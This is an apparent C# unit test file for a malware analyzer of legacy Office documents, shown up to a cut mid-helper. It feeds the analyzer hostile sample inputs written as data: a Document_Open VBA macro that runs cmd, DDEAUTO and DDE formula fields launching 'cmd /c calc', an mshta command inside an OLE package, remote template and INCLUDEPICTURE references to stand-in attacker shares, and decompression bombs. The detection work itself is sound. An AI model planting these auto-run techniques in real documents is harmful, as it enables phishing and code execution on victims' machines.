using System.Buffers.Binary;
using System.Text;
using NineLives.Core.Models;
using NineLives.Core.Services;
using Xunit;

namespace NineLives.Tests;

/// <summary>
/// Office files from before 2007, and what newer ones keep in the same container. The samples come from LibreOffice, or
/// were opened with it, which tries the password that is built into Excel just as Excel does.
/// </summary>
public sealed class LegacyOfficeTests
{
    private const string Link = "https://portal-login.phish-test.sbs/verify?id=1";

    private static readonly StaticArtifactAnalyzer Analyzer = new(new IocExtractor());

    [Theory]
    [InlineData("locked.doc")]
    [InlineData("locked.xls")]
    [InlineData("locked.xlsx")]
    public void DocumentWithAPassword_IsNotCalledBenign(string sample)
    {
        var result = Analyze(sample, Sample(sample));

        Assert.Equal(ThreatVerdict.Unknown, result.Verdict);
        Assert.Contains(result.Findings, f => f.StartsWith("The document is protected with a password", StringComparison.Ordinal));
    }

    [Theory]
    [InlineData("builtin-password.xls")]
    [InlineData("builtin-password-2002.xls")]
    [InlineData("builtin-password-2007.xlsx")]
    [InlineData("builtin-password-2010.xlsx")]
    public void WorkbookWithThePasswordOfExcel_IsReadAndSuspicious(string sample)
    {
        var result = Analyze(sample, Sample(sample));

        Assert.Equal(ThreatVerdict.Suspicious, result.Verdict);
        Assert.Contains(result.CarvedIocs, i => i.Value == Link);
        Assert.Contains(result.Findings, f => f.Contains("built into Excel"));
        Assert.DoesNotContain(result.Findings, AnalysisGap.IsIn);
    }

    /// <summary>Whoever writes the file decides how often the password is hashed.</summary>
    [Fact]
    public void PasswordThatTakesForever_IsNotTried()
    {
        var file = Encoding.Latin1.GetString(Sample("builtin-password-2010.xlsx")).Replace("spinCount=\"100000\"", "spinCount=\"999999\"", StringComparison.Ordinal);
        var clock = TimeLimit.Start();

        Assert.Equal(ThreatVerdict.Unknown, Analyze("a.xlsx", Encoding.Latin1.GetBytes(file)).Verdict);
        TimeLimit.Check(clock, seconds: 1);
    }

    /// <summary>All documents of an upload share what may be spent on passwords.</summary>
    [Fact]
    public void PasswordsOfManyDocuments_AreTriedWithinOneLimit()
    {
        Assert.All(["builtin-password-2007.xlsx", "builtin-password-2010.xlsx"], name =>
        {
            var file = CompoundFile.Open(Sample(name))!.Root;
            byte[]? Decrypt(AnalysisBudget budget) => OfficeDecryption.DecryptPackage(file["EncryptionInfo"]!, file["EncryptedPackage"]!, budget, out _);

            Assert.NotNull(Decrypt(new AnalysisBudget()));
            Assert.Null(Decrypt(new AnalysisBudget { BuiltInTriesLeft = 0, HashRoundsLeft = 40_000 }));
        });
    }

    [Theory] // The examples of the specification, MS-OVBA section 3.2
    [InlineData("0119B000616263646566676800696A6B6C6D6E6F70007172737475762E", "abcdefghijklmnopqrstuv.")]
    [InlineData("012FB00023616161626364658266007061676869 6A0138086 16B6C00306D6E6F7006710270041072737475761077 78797A003C", "#aaabcdefaaaaghijaaaaaklaaamnopqaaaaaaaaaaaarstuvwxyzaaa")]
    [InlineData("0103B002614500", "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa")]
    public void CompressedMacros_AreDecompressed(string compressed, string expected)
    {
        var work = 1000;
        Assert.Equal(expected, Encoding.Latin1.GetString(LegacyOffice.Decompress(Convert.FromHexString(compressed.Replace(" ", string.Empty, StringComparison.Ordinal)), 5000, ref work)));
    }

    [Fact]
    public void MacroSource_IsReadAsProgramCode()
    {
        var code = $"Attribute VB_Name = \"ThisDocument\"\r\nSub Document_Open()\r\n  CreateObject(\"WScript.Shell\").Run \"cmd /c start {Link}\"\r\nEnd Sub\r\n";
        var module = new Node("ThisDocument", [.. new byte[70], .. Compress(code)]);
        var file = CompoundFileWriter.Write([new("WordDocument", new byte[5000]), new("Macros", Children: [new("VBA", Children: [module, new("_VBA_PROJECT", new byte[100])])])]);
        Assert.DoesNotContain(Link, Encoding.Latin1.GetString(file));

        var result = Analyze("a.doc", file);

        Assert.Contains(result.CarvedIocs, i => i.Value == Link);
        Assert.DoesNotContain(result.CarvedIocs, i => i.Value.Contains("shell", StringComparison.OrdinalIgnoreCase));
        Assert.Contains(result.MatchedRules, r => r.RuleId == "NL-YARA-003" && r.MatchedIndicators.Contains("Document_Open"));
        Assert.Contains(result.MatchedRules, r => r.RuleId == "NL-YARA-014");
    }

    [Fact]
    public void MacroSheetOfExcel4_IsFound()
    {
        static byte[] Workbook(byte kind) => [.. Record(0x809, new byte[16]), .. Record(0x85, [0, 0, 0, 0, 0, kind, 5, 0, .. "Sheet"u8]), .. Record(0x0A, [])];

        Assert.Contains(Analyze("a.xls", CompoundFileWriter.Write([new("Workbook", Workbook(1))])).MatchedRules, r => r.RuleId == "NL-YARA-014");
        Assert.Equal(ThreatVerdict.Benign, Analyze("a.xls", CompoundFileWriter.Write([new("Workbook", Workbook(0))])).Verdict);
    }

    [Fact]
    public void FilePackedIntoADocument_IsAnalysedOnItsOwn()
    {
        var program = new byte[2000];
        "MZ"u8.CopyTo(program);
        program[60] = 0x80;
        "PE\0\0"u8.CopyTo(program.AsSpan(0x80));
        byte[] packed = [0, 0, 0, 0, 2, 0, .. "Invoice\0C:\\a\\invoice.exe\0"u8, 0, 0, 3, 0, 4, 0, 0, 0, .. "C:\\\0"u8, .. BitConverter.GetBytes(program.Length), .. program, 9, 9, 9];

        var result = Analyze("a.doc", CompoundFileWriter.Write([new("WordDocument", new byte[5000]), new("ObjectPool", Children: [new("_1", Children: [new("\u0001Ole10Native", packed)])])]));

        var file = Assert.Single(result.Attachments!);
        Assert.Equal(("invoice.exe", "Windows PE Executable (MZ/PE)", program.Length, "a.doc"), (file.FileName, file.DetectedFileType, (int)file.SizeBytes, file.ContainedIn));
        Assert.Equal(ThreatVerdict.Unknown, result.Verdict);
    }

    /// <summary>Windows finds the parts of these files whatever the case of their names is.</summary>
    [Fact]
    public void NamesOfStreams_AreNotCaseSensitive()
    {
        byte[] packed = [0, 0, 0, 0, 2, 0, .. "note.txt\0C:\\a\0"u8, 0, 0, 3, 0, 4, 0, 0, 0, .. "C:\\run.js\0"u8, 2, 0, 0, 0, .. "x="u8];
        var result = Analyze("a.doc", CompoundFileWriter.Write([new("WORDDOCUMENT", new byte[5000]), new("\u0001OLE10nAtIvE", packed)]));

        // The label is only what a reader sees
        Assert.Equal("run.js", Assert.Single(result.Attachments!).FileName);
        Assert.Contains(result.MatchedRules, r => r.RuleId == "NL-YARA-017");

        var locked = new byte[5000];
        locked[11] = 1;
        Assert.Equal(ThreatVerdict.Unknown, Analyze("a.doc", CompoundFileWriter.Write([new("wordDocument", locked)])).Verdict);
        Assert.Equal(ThreatVerdict.Unknown, Analyze("a.doc", CompoundFileWriter.Write([new("WordDocument", new byte[5000]), new("WORDDOCUMENT", locked)])).Verdict);
    }

    [Fact]
    public void FormulaOfMathType_IsNoExploitForTheEquationEditor()
    {
        static byte[] Document(byte editor) => CompoundFileWriter.Write([new("WordDocument", new byte[5000]), new("_1", Children: [new("Equation Native", new byte[90])], Class: new($"0002CE{editor:X2}-0000-0000-C000-000000000046"))]);

        Assert.Contains(Analyze("a.doc", Document(2)).MatchedRules, r => r.RuleId == "NL-YARA-015");
        Assert.Equal(ThreatVerdict.Benign, Analyze("a.doc", Document(3)).Verdict);
    }

    [Fact]
    public void ObjectThatIsNotRead_IsNamedOrLeavesAGap()
    {
        static StaticArtifactAnalysisResult With(string name, byte[] content) => Analyze("a.doc", CompoundFileWriter.Write([new("WordDocument", new byte[5000]), new("_1", Children: [new(name, content)])]));

        Assert.Equal(ThreatVerdict.Unknown, With("Contents", [1, 2, 3]).Verdict);
        Assert.Equal(ThreatVerdict.Benign, With("CONTENTS", [40, 0, 0, 0, 4, 0, 0, 0, 4, 0, 0, 0, 1, 0, 24, 0, .. new byte[100]]).Verdict);
        Assert.Equal(ThreatVerdict.Unknown, With("CONTENTS", [40, 0, 0, 0, .. new byte[100]]).Verdict);
        Assert.Equal(ThreatVerdict.Unknown, With("\u0003OCXDATA", [1, 2, 3]).Verdict);
        Assert.Equal(ThreatVerdict.Unknown, With("Ctls", [1, 2, 3]).Verdict);
        Assert.All([Link, @"\\files.phish-test.sbs\share\a.doc"], address =>
        {
            Assert.Contains(With("\u0001Ole", [1, 0, 0, 2, 9, 0, 0, 0, 1, .. Encoding.Unicode.GetBytes(address)]).MatchedRules, r => r.RuleId == "NL-YARA-016");
            Assert.Contains(With("\u0001Ole", [1, 0, 0, 2, 9, 0, 0, 0, 1, .. Encoding.ASCII.GetBytes(address)]).MatchedRules, r => r.RuleId == "NL-YARA-016");
        });
        Assert.Equal(ThreatVerdict.Benign, With("\u0001Ole", [1, 0, 0, 2, 9, 0, 0, 0, 1, .. Encoding.Unicode.GetBytes(@"C:\Reports\a.xls")]).Verdict);

        // A name that programs without a mouse click run, and a command in place of a file
        byte[] Packed(byte kind, string copy) => [0, 0, 0, 0, 2, 0, .. "note.txt\0C:\\a\0"u8, 0, 0, kind, 0, .. kind == 3 ? BitConverter.GetBytes(copy.Length + 1) : [], .. Encoding.ASCII.GetBytes(copy), 0, 2, 0, 0, 0, .. "x="u8];
        Assert.Contains(With("\u0001Ole10Native", Packed(3, @"C:\run.js.")).MatchedRules, r => r.RuleId == "NL-YARA-017");
        Assert.Contains(With("\u0001Ole10Native", Packed(1, "mshta.exe a")).MatchedRules, r => r.RuleId == "NL-YARA-002");
        Assert.Equal(ThreatVerdict.Unknown, With("\u0001Ole10Native", Packed(1, "a.exe")).Verdict);
    }

    /// <summary>PowerPoint keeps macros and objects as files in its main stream, mostly compressed.</summary>
    [Fact]
    public void ObjectsInAPresentation_AreAnalysed()
    {
        var project = CompoundFileWriter.Write([new("VBA", Children: [new("_VBA_PROJECT", new byte[100])])]);
        static byte[] Record(byte instance, byte[] data) => [(byte)(instance << 4), 0, 0x11, 0x10, .. BitConverter.GetBytes(data.Length), .. data];
        byte[] main = [0x0F, 0, 0xE8, 3, 16, 0, 0, 0, .. new byte[16]];

        Assert.All([Record(1, [.. BitConverter.GetBytes(project.Length), .. Deflate(project)]), Record(0, project)], record =>
        {
            var result = Analyze("a.ppt", CompoundFileWriter.Write([new("PowerPoint Document", [.. main, .. record, .. new byte[4096]])]));
            Assert.Contains(result.Attachments!, a => a.MatchedRules.Any(r => r.RuleId == "NL-YARA-014"));
            Assert.Equal(ThreatVerdict.Suspicious, result.Verdict);
        });

        // The header says whether the rest is encrypted
        StaticArtifactAnalysisResult With(uint mark) => Analyze("a.ppt", CompoundFileWriter.Write([new("PowerPoint Document", [.. main, .. new byte[5000]]), new("Current User", [.. new byte[12], .. BitConverter.GetBytes(mark), .. new byte[20]])]));
        Assert.Equal(ThreatVerdict.Benign, With(0xE391C05F).Verdict);
        Assert.Equal(ThreatVerdict.Unknown, With(0xF3D1C4DF).Verdict);
    }

    /// <summary>Data from another program, which can be the command line.</summary>
    [Fact]
    public void CommandInAnOldDocument_IsFound()
    {
        const string field = "\u0013 DDEAUTO c:\\\\windows\\\\cmd.exe \"/c calc\" \u0014Invoice\u0015";
        static byte[] Book(string source) => [.. Record(0x809, new byte[16]), .. Record(0x1AE, [1, 0, (byte)source.Length, 0, 0, .. Encoding.Latin1.GetBytes(source)]), .. Record(0x0A, [])];

        Assert.All([Encoding.Latin1, Encoding.Unicode], encoding =>
        {
            var result = Analyze("a.doc", CompoundFileWriter.Write([new("WordDocument", [.. new byte[1500], .. encoding.GetBytes(field), .. new byte[4000]])]));
            Assert.Contains(result.MatchedRules, r => r.RuleId == "NL-YARA-020" && r.MatchedIndicators.Single().EndsWith("\"/c calc\"", StringComparison.Ordinal));
        });
        Assert.Contains(Analyze("a.xls", CompoundFileWriter.Write([new("Workbook", Book("cmd\u0003/c calc"))])).MatchedRules, r => r.RuleId == "NL-YARA-020");
        Assert.Contains(Analyze("a.xls", CompoundFileWriter.Write([new("Workbook", Book("Word.Document.8\u0003https://phish-test.sbs/a.doc"))])).MatchedRules, r => r.RuleId == "NL-YARA-016");
        Assert.Equal(ThreatVerdict.Benign, Analyze("a.xls", CompoundFileWriter.Write([new("Workbook", Book("Word.Document.8\u0003C:\\a.doc")), new("a", new byte[5])])).Verdict);
    }

    /// <summary>Programs find an entry in every storage that points to it, and this reader only in the first one.</summary>
    [Fact]
    public void EntryThatTwoStoragesShare_LeavesAGap()
    {
        var file = CompoundFileWriter.Write([new("WordDocument", new byte[5000]), new("a", Children: [new("x", [1])]), new("b", Children: [])]);
        int EntryOf(char name) => file.AsSpan().IndexOf((ReadOnlySpan<byte>)[(byte)name, .. new byte[63], 4, 0, 1]);
        var (a, b) = (EntryOf('a'), EntryOf('b'));
        Assert.Equal(ThreatVerdict.Benign, Analyze("a.doc", file).Verdict);

        file.AsSpan(a + 76, 4).CopyTo(file.AsSpan(b + 76));
        Assert.Contains(Analyze("a.doc", file).Findings, f => f.Contains("damaged") && AnalysisGap.IsIn(f));
    }

    [Theory]
    [InlineData("a.doc", "<?xml version='1.0'?><?mso-application progid='Word.Document'?><w:wordDocument xmlns:w='http://schemas.microsoft.com/office/word/2003/wordml'><w:docSuppData><w:binData w:name='x.mso'>AAAA</w:binData></w:docSuppData></w:wordDocument>", "NL-YARA-014")]
    [InlineData("a.doc", "<?xml version='1.0'?><w:wordDocument xmlns:w='http://schemas.microsoft.com/office/word/2003/wordml'><w:p><w:instrText>DDEAUTO cmd /c calc</w:instrText></w:p></w:wordDocument>", "NL-YARA-020")]
    [InlineData("a.doc", "<pkg:package xmlns:pkg='http://schemas.microsoft.com/office/2006/xmlPackage'><pkg:part pkg:name='/word/run.js'><pkg:binaryData>eD0x\n</pkg:binaryData></pkg:part></pkg:package>", "NL-YARA-017")]
    [InlineData("a.doc", "<?xml version='1.0'?><w:wordDocument xmlns:w='http://schemas.microsoft.com/office/word/2003/wordml'><w:docPr><w:attachedTemplate w:val='\\\\files.sign-in.example.net\\share\\a.dotm'/></w:docPr></w:wordDocument>", "NL-YARA-016")]
    [InlineData("a.doc", "<?xml version='1.0'?><w:wordDocument xmlns:w='http://schemas.microsoft.com/office/word/2003/wordml'><w:frame><w:sourceFileName w:val='https://files.sign-in.example.net/a.htm'/></w:frame></w:wordDocument>", "NL-YARA-016")]
    [InlineData("a.doc", "<?xml version='1.0'?><w:wordDocument xmlns:w='http://schemas.microsoft.com/office/word/2003/wordml' xmlns:v='urn:schemas-microsoft-com:vml'><v:imagedata src='\\\\files.sign-in.example.net\\a.png'/></w:wordDocument>", "NL-YARA-022")]
    [InlineData("a.xml", "<?xml version='1.0'?><Workbook xmlns='urn:schemas-microsoft-com:office:spreadsheet' xmlns:ss='urn:schemas-microsoft-com:office:spreadsheet'><Cell ss:Formula=\"=cmd|'/c calc'!A0\"/></Workbook>", "NL-YARA-020")]
    public void DocumentAsText_IsReadLikeADocument(string name, string content, string rule) =>
        Assert.Contains(Analyze(name, Encoding.ASCII.GetBytes(content)).MatchedRules, r => r.RuleId == rule);

    /// <summary>The address in a field does not need quotes, and a picture is loaded without a click.</summary>
    [Theory]
    [InlineData(@"INCLUDEPICTURE ""\\\\files.sign-in.example.net\\share\\a.png"" \d", ThreatVerdict.Suspicious)]
    [InlineData(@"INCLUDEPICTURE ""\\files.sign-in.example.net\a.png""", ThreatVerdict.Suspicious)]
    [InlineData(@"INCLUDEPICTURE \d \\files.sign-in.example.net\\a.png", ThreatVerdict.Suspicious)]
    [InlineData(@"LINK Excel.Sheet.8 \\files.sign-in.example.net\\a.xls ""A1"" \a", ThreatVerdict.Suspicious)]
    [InlineData(@"INCLUDEPICTURE \d ""\\\\files.sign-in.example.net\\share\\a.png"" \* MERGEFORMAT", ThreatVerdict.Suspicious)]
    [InlineData(@"INCLUDEPICTURE \* MERGEFORMAT ""\\\\files.sign-in.example.net\\share\\a.png""", ThreatVerdict.Suspicious)]
    [InlineData(@"INCLUDEPICTURE""\\\\files.sign-in.example.net\\share\\a.png""", ThreatVerdict.Suspicious)]
    [InlineData(@"INCLUDETEXT \c AnsiText ""\\\\files.sign-in.example.net\\share\\a.txt"" \* CHARFORMAT", ThreatVerdict.Suspicious)]
    [InlineData(@"LINK ""Excel.Sheet.12"" ""\\\\files.sign-in.example.net\\share\\a.xlsx"" ""a"" \a \f 0", ThreatVerdict.Suspicious)]
    [InlineData(@"HYPERLINK \o ""a tip"" ""\\files.sign-in.example.net\\a""", ThreatVerdict.Unknown)]
    [InlineData(@"HYPERLINK \\files.sign-in.example.net\\a", ThreatVerdict.Unknown)]
    [InlineData(@"HYPERLINK \l ""a bookmark""", ThreatVerdict.Benign)]
    [InlineData(@"INCLUDEPICTURE ""C:\\pictures\\a.png""", ThreatVerdict.Benign)]
    public void ShareInAField_IsFound(string field, ThreatVerdict verdict)
    {
        var xml = $"<w:wordDocument xmlns:w='http://schemas.microsoft.com/office/word/2003/wordml'><w:p><w:instrText>{field}</w:instrText></w:p></w:wordDocument>";
        var rtf = $"{{\\rtf1 {{\\field{{\\*\\fldinst {field.Replace(@"\", @"\\", StringComparison.Ordinal)}}}}}}}";

        Assert.All([("a.doc", xml), ("a.rtf", rtf)], ((string Name, string Content) file) =>
        {
            var result = Analyze(file.Name, Encoding.ASCII.GetBytes(file.Content));
            Assert.Equal((verdict, verdict == ThreatVerdict.Suspicious), (result.Verdict, result.MatchedRules.Any(r => r.RuleId == "NL-YARA-022")));
        });
    }

    /// <summary>Excel asks before it reads another file, and also notes where it has saved this one.</summary>
    [Theory]
    [InlineData("<worksheet><c><f>'\\\\files.sign-in.example.net\\share\\[a.xlsx]b'!A1</f></c></worksheet>", ThreatVerdict.Unknown)]
    [InlineData("<connections><connection odcFile='\\\\files.sign-in.example.net\\share\\a.odc'/></connections>", ThreatVerdict.Unknown)]
    [InlineData("<workbook><absPath url='\\\\fs01.contoso.com\\finance\\'/></workbook>", ThreatVerdict.Benign)]
    [InlineData("<worksheet><c><f>SUM(A1:A3)</f></c></worksheet>", ThreatVerdict.Benign)]
    public void OtherFileInAWorkbook_IsOnlyAGap(string part, ThreatVerdict verdict) =>
        Assert.Equal(verdict, Analyze("a.xml", Encoding.ASCII.GetBytes($"<p:package xmlns:p='http://schemas.microsoft.com/office/2006/xmlPackage'>{part}</p:package>")).Verdict);

    /// <summary>Two values next to each other are not one address, but the pieces of a word in a paragraph are.</summary>
    [Fact]
    public void ValuesOfElements_AreNotJoined()
    {
        var values = Analyze("a.xml", "<p:package xmlns:p='http://schemas.microsoft.com/office/2006/xmlPackage'><icon>https://files.sign-in.example.net/a.png</icon><license>https://files.sign-in.example.net/b.md</license></p:package>"u8.ToArray()).CarvedIocs.Select(i => i.Value).ToList();
        Assert.Contains("https://files.sign-in.example.net/a.png", values);
        Assert.Contains("https://files.sign-in.example.net/b.md", values);

        Assert.Contains("https://files.sign-in.example.net/a.png", Analyze("a.xml", "<p:package xmlns:p='http://schemas.microsoft.com/office/2006/xmlPackage'><p><r><t>https://files.sign-</t></r><r><t>in.example.net/a.png</t></r></p></p:package>"u8.ToArray()).CarvedIocs.Select(i => i.Value));
    }

    /// <summary>Office installs the program that a property of the document names.</summary>
    [Fact]
    public void RemoteAddIn_IsFound()
    {
        static StaticArtifactAnalysisResult With(string location) => Analyze("a.xml", Encoding.ASCII.GetBytes($"<p:package xmlns:p='http://schemas.microsoft.com/office/2006/xmlPackage'><property name='_AssemblyLocation'><lpwstr>{location}</lpwstr></property></p:package>"));

        Assert.Contains(With("https://files.sign-in.example.net/a.vsto|4712").MatchedRules, r => r.RuleId == "NL-YARA-016");
        Assert.Equal(ThreatVerdict.Benign, With("a.vsto|vstolocal").Verdict);

        // Instructions for one are only a text
        Assert.Equal(ThreatVerdict.Benign, Analyze("a.xml", "<w:wordDocument xmlns:w='http://schemas.microsoft.com/office/word/2003/wordml'><w:p><w:r><w:t>https://it.example/a.vsto</w:t></w:r></w:p></w:wordDocument>"u8.ToArray()).Verdict);
    }

    [Fact]
    public void TemplateOnTheOwnComputer_IsNothingUnusual() =>
        Assert.Equal(ThreatVerdict.Benign, Analyze("a.doc", @"<w:wordDocument xmlns:w='http://schemas.microsoft.com/office/word/2003/wordml'><w:docPr><w:attachedTemplate w:val='C:\Templates\Normal.dot'/></w:docPr></w:wordDocument>"u8.ToArray()).Verdict);

    /// <summary>The element of the document counts, whatever is in front of it and however its namespace is written.</summary>
    [Theory]
    [InlineData("<!-- COMMENT --><p:package xmlns:p='http://schemas.microsoft.com/office/2006/xmlPackage'>")]
    [InlineData("<p:package xmlns:p='http://schemas.microsoft.com/office/2006/xmlPackag&#101;'>")]
    public void DocumentAsText_IsRecognisedByItsFirstElement(string start)
    {
        var content = $"<?xml version='1.0'?>{start.Replace("COMMENT", new string('x', 20_000), StringComparison.Ordinal)}<p:part p:name='/word/run.js'><p:binaryData>eD0x</p:binaryData></p:part></p:package>";

        Assert.All([Encoding.ASCII, Encoding.Unicode], encoding =>
            Assert.Equal("run.js", Assert.Single(Analyze("a.doc", [.. encoding.GetPreamble(), .. encoding.GetBytes(content)]).Attachments!).FileName));
    }

    /// <summary>What a report says is there as it is, and also what formatting has cut into pieces.</summary>
    [Fact]
    public void TextOfADocumentInXml_IsSearched()
    {
        var result = Analyze("report.xml", Encoding.ASCII.GetBytes("<?xml version='1.0'?><w:wordDocument xmlns:w='http://schemas.microsoft.com/office/word/2003/wordml'><w:body><w:p><w:r><w:t>The file " +
            "2d711642b726b04401627ca9fbac32f5c8530fb1903cc4db02258717921a4881 calls 203.0.113.7, says soc@fabrikam-security.com</w:t></w:r></w:p><w:p><w:r><w:t>https://portal-login.</w:t></w:r><w:r><w:t>phish-test.sbs/verify?id=1</w:t></w:r></w:p></w:body></w:wordDocument>"));

        Assert.Equal("Office XML Document", result.DetectedFileType);
        Assert.All([IocType.Sha256, IocType.IpAddress, IocType.Email], type => Assert.Contains(result.CarvedIocs, i => i.Type == type));
        Assert.Contains(result.CarvedIocs, i => i.Value == Link);
    }

    /// <summary>Office writes macro projects and objects like this outside its binary formats.</summary>
    [Fact]
    public void WrapperOfAMacroProject_IsOpened()
    {
        var project = CompoundFileWriter.Write([new("WordDocument", new byte[5000]), new("VBA", Children: [new("_VBA_PROJECT", new byte[100])])]);
        var harmless = CompoundFileWriter.Write([new("WordDocument", new byte[5000])]);

        Assert.Equal(project, OfficeXml.Unwrap(Wrap(project), new AnalysisBudget()));
        Assert.Equal(project, OfficeXml.Unwrap([.. "ActiveMime"u8, .. new byte[40], .. Deflate(project)], new AnalysisBudget()));
        Assert.Null(OfficeXml.Unwrap("ActiveMime x"u8.ToArray(), new AnalysisBudget()));
        Assert.Equal(ThreatVerdict.Unknown, Analyze("a.mso", [.. "ActiveMime"u8, .. new byte[500]]).Verdict);

        // The header says where the data is, so what is in front of it is a decoy
        Assert.All([Wrap(project), Wrap(project, Deflate(harmless))], wrapped =>
        {
            var direct = Analyze("oledata.mso", wrapped);
            Assert.Equal(("OLE2 Compound Document / MSI", ThreatVerdict.Suspicious, (long)wrapped.Length), (direct.DetectedFileType, direct.Verdict, direct.SizeBytes));

            var data = Convert.ToBase64String(wrapped);
            Assert.All([WebArchive("", data), WebArchive("X-Info: a\r\n", data), WebArchive($"Invoice 4711\r\nX-Info: {new string('a', 20_000)}\r\n", data), WebArchive("", data, parts: 300),
                $"<?xml version='1.0'?><w:wordDocument xmlns:w='http://schemas.microsoft.com/office/word/2003/wordml'><w:pict><w:binData w:name='a.png'>iVBORw0KGgo=</w:binData><w:binData w:name='oledata.mso'>{data}</w:binData></w:pict></w:wordDocument>"],
                document => Assert.Contains(Analyze("a.doc", Encoding.ASCII.GetBytes(document)).Attachments!, a => a is { FileName: "oledata.mso", Verdict: ThreatVerdict.Suspicious }));
        });

        var many = Analyze("a.mht", Encoding.ASCII.GetBytes(WebArchive("", Convert.ToBase64String(Wrap(project)), parts: 1100)));
        Assert.Contains(many.Findings, f => f.Contains("more parts than are read"));
    }

    /// <summary>Exactly what was in it comes out, also behind the first piece, or nothing when there is more than may be read.</summary>
    [Fact]
    public void WrappedFile_IsUnpackedWholeOrNotAtAll()
    {
        var content = Enumerable.Range(0, 200_000).Select(i => (byte)(i * 7 / 3)).ToArray();
        var budget = new AnalysisBudget();
        var left = budget.BytesLeft;

        Assert.Equal(content, OfficeXml.Unwrap(Wrap(content), budget));
        Assert.Equal(left - content.Length, budget.BytesLeft);

        budget.Take(budget.BytesLeft - 100_000);
        Assert.Null(OfficeXml.Unwrap(Wrap(content), budget));
        Assert.Null(OfficeXml.Unwrap([.. "ActiveMime"u8, .. new byte[600]], new AnalysisBudget()));
    }

    /// <summary>A few kilobytes can hold hundreds of these, each of which expands to megabytes.</summary>
    [Fact]
    public void ManyWrappedFiles_AreUnpackedWithinTheLimits()
    {
        var bomb = Convert.ToBase64String(Wrap(new byte[8 * 1024 * 1024]));
        var beginnings = Convert.ToBase64String([.. "ActiveMime"u8, .. new byte[40], .. Enumerable.Repeat(Deflate(new byte[4 * 1024 * 1024])[..^8], 5).SelectMany(b => b)]);
        var clock = TimeLimit.Start();
        var before = GC.GetAllocatedBytesForCurrentThread();

        Assert.All([bomb, beginnings], data =>
        {
            var parts = string.Concat(Enumerable.Repeat($"<p:part p:name='a.bin'><p:binaryData>{data}</p:binaryData></p:part>", 100));
            Assert.Equal(ThreatVerdict.Unknown, Analyze("a.xml", Encoding.ASCII.GetBytes($"<p:package xmlns:p='http://schemas.microsoft.com/office/2006/xmlPackage'>{parts}</p:package>")).Verdict);
        });

        Assert.InRange(GC.GetAllocatedBytesForCurrentThread() - before, 0, 500_000_000);
        TimeLimit.Check(clock, seconds: 10);
    }

    [Fact]
    public void TextInPieces_IsPutTogether()
    {
        // The address crosses the border between two sectors
        var text = new byte[6000];
        Encoding.ASCII.GetBytes(Link).CopyTo(text, 1010);
        var scattered = CompoundFileWriter.Write([new("WordDocument", text)], isScattered: true);
        Assert.DoesNotContain(Link, Encoding.Latin1.GetString(scattered));

        Assert.All([scattered, CompoundFileWriter.Write([new("WordDocument", text)])], file => Assert.Contains(Analyze("a.doc", file).CarvedIocs, i => i.Value == Link));
    }

    /// <summary>Pictures make a document large, and its text is somewhere between them.</summary>
    [Fact]
    public void TextInTheMiddleOfALargeDocument_IsFound()
    {
        var text = new byte[5_000_000];
        Encoding.ASCII.GetBytes(Link).CopyTo(text, 3_500_000);

        Assert.Contains(Analyze("a.doc", CompoundFileWriter.Write([new("WordDocument", text)])).CarvedIocs, i => i.Value == Link);
        Assert.Contains(Analyze("a.doc", CompoundFileWriter.Write([new("Data", new byte[3_400_000]), new("WordDocument", text[3_400_000..3_600_000]), new("Pictures", new byte[2_000_000])])).CarvedIocs, i => i.Value == Link);
    }

    [Fact]
    public void DocumentOfAnotherKind_IsNotCalledBenign()
    {
        Assert.Equal(ThreatVerdict.Unknown, Analyze("a.dat", CompoundFileWriter.Write([new("Something", new byte[5000])])).Verdict);
        Assert.Equal(ThreatVerdict.Unknown, Analyze("a.doc", Sample("locked.doc")[..600]).Verdict);
        Assert.Equal(ThreatVerdict.Benign, Analyze("a.doc", CompoundFileWriter.Write([new("WordDocument", new byte[5000])])).Verdict);
    }

    [Fact]
    public void HostileFiles_TakeLittleTime()
    {
        // Parts that announce data and hold none, behind many beginnings of a macro
        var empty = Enumerable.Repeat<byte[]>([0, 0xB0, 0], 9000).SelectMany(c => c);
        var beginnings = Enumerable.Repeat<byte[]>([1, 8, 0xB0, 0, .. "Attribut"u8], 2000).SelectMany(c => c);
        var sheets = Enumerable.Repeat(Record(0x85, [0, 0, 0, 0, 0, 1]), 5000).SelectMany(c => c);
        var clock = TimeLimit.Start();

        Analyze("a.doc", CompoundFileWriter.Write([new("WordDocument", [.. beginnings, .. empty])]));
        Analyze("a.xls", CompoundFileWriter.Write([new("Workbook", [.. sheets])]));

        // Each folder with an encrypted document of its own, and many files with one each
        var agile = CompoundFile.Open(Sample("builtin-password-2010.xlsx"))!.Root;
        Node[] package = [new("EncryptionInfo", agile["EncryptionInfo"]), new("EncryptedPackage", new byte[100])];
        Analyze("a.doc", CompoundFileWriter.Write([new("WordDocument", new byte[5000]), .. Enumerable.Range(0, 20).Select(i => new Node($"_{i}", Children: package))]));
        var budget = new AnalysisBudget();
        Assert.All(Enumerable.Range(0, 200), _ => OfficeDecryption.DecryptPackage(agile["EncryptionInfo"]!, new byte[100], budget, out string? _));

        var random = new Random(1);
        foreach (var sample in new[] { "builtin-password.xls", "builtin-password-2002.xls", "builtin-password-2007.xlsx", "locked.doc" })
        {
            var file = Sample(sample);
            for (var round = 0; round < 40; round++)
            {
                var damaged = (byte[])file.Clone();
                for (var i = 0; i < 1 + (round % 20); i++)
                {
                    damaged[random.Next(8, random.Next(2) == 0 ? damaged.Length : 2048)] = (byte)random.Next(256);
                }

                Analyze(sample, damaged);
            }
        }

        TimeLimit.Check(clock, seconds: 15);
    }

    private static StaticArtifactAnalysisResult Analyze(string name, byte[] content) => Analyzer.Analyze(name, content);

    /// <summary>The header of these files says how far behind it the data begins.</summary>
    private static byte[] Wrap(byte[] project, byte[]? decoy = null)
    {
        var header = new byte[50];
        "ActiveMime"u8.CopyTo(header);
        BinaryPrimitives.WriteUInt16LittleEndian(header.AsSpan(30), (ushort)(4 + (decoy?.Length ?? 0)));
        return [.. header, .. decoy ?? [], .. Deflate(project)];
    }

    private static byte[] Deflate(byte[] content)
    {
        using var compressed = new MemoryStream();
        using (var zlib = new System.IO.Compression.ZLibStream(compressed, System.IO.Compression.CompressionLevel.Optimal, leaveOpen: true))
        {
            zlib.Write(content);
        }

        return compressed.ToArray();
    }

    private static string WebArchive(string front, string project, int parts = 1) =>
        $"{front}MIME-Version: 1.0\r\nContent-Type: multipart/related; boundary=b\r\n\r\n" +
        string.Concat(Enumerable.Repeat("--b\r\nContent-Type: text/html\r\n\r\n<p>x</p>\r\n", parts)) +
